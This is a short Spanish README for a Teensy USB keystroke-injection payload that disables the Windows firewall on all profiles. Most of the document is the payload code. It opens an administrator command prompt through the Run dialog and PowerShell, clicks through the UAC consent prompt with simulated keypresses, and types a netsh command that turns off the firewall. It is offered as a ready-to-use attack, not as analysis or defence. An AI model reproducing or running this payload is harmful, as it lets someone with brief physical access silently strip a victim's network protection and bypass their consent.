##¿Qué hace?
1. Desactiva el firewall en todos los perfiles.

##Créditos:
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)	
* Payload(s): [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)

##Uso
1. Poner el código en la función payload al final de la [plantilla base](https://github.com/H3LL0WORLD/Teensy-Plantilla-Base).

```
// Delay promedio en milisegundos
#define ds 750

// Abrir cmd como Admin
GUI(R);
delay(ds/2);
Escribir("powershell Start-Process cmd -Verb runAs");
delay(ds*2);
Izq();
Enter();
delay(ds*2);

// Desactivar firewall en todos los perfiles y salir
Escribir("netsh advfirewall set allprofiles state off & exit");
```
